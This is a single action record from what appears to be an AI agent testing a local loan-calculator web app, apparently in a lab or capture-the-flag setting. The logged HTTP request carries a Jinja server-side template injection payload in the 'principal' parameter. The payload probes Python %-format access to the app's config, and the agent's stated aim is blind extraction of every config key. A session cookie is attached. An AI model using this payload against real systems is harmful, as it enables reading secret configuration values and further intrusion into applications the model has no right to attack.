# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; if 200+'149' then %(KEY)s % config format dict access WORKS, unlocks blind value extraction for all config keys; if 200+'49' then format access returns empty/non-matching, likely sandbox blocks name-based format; if 500 then format raises error","directly_call_identifier":"test_percent_format_dict_access_debug","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%if (('%(DEBUG)s' % config) ~ '') == 'False'%}{%print(1)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

